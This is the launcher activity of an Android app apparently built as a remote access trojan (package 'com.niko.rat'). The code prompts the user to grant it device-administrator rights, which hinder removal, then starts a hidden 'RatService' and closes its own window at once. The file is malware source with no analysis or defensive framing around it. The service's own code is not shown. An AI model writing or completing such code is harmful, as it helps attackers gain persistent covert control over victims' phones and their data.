package com.niko.rat

import android.app.admin.DevicePolicyManager
import android.content.ComponentName
import android.content.Intent
import android.os.Build
import android.os.Bundle
import androidx.appcompat.app.AppCompatActivity

class MainActivity : AppCompatActivity() {
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        val dpm = getSystemService(DEVICE_POLICY_SERVICE) as DevicePolicyManager
        val adminComponent = ComponentName(this, AdminReceiver::class.java)
        if (!dpm.isAdminActive(adminComponent)) {
            val intent = Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN)
            intent.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, adminComponent)
            startActivity(intent)
        }
        val serviceIntent = Intent(this, RatService::class.java)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) startForegroundService(serviceIntent) else startService(serviceIntent)
        finish()
    }
}
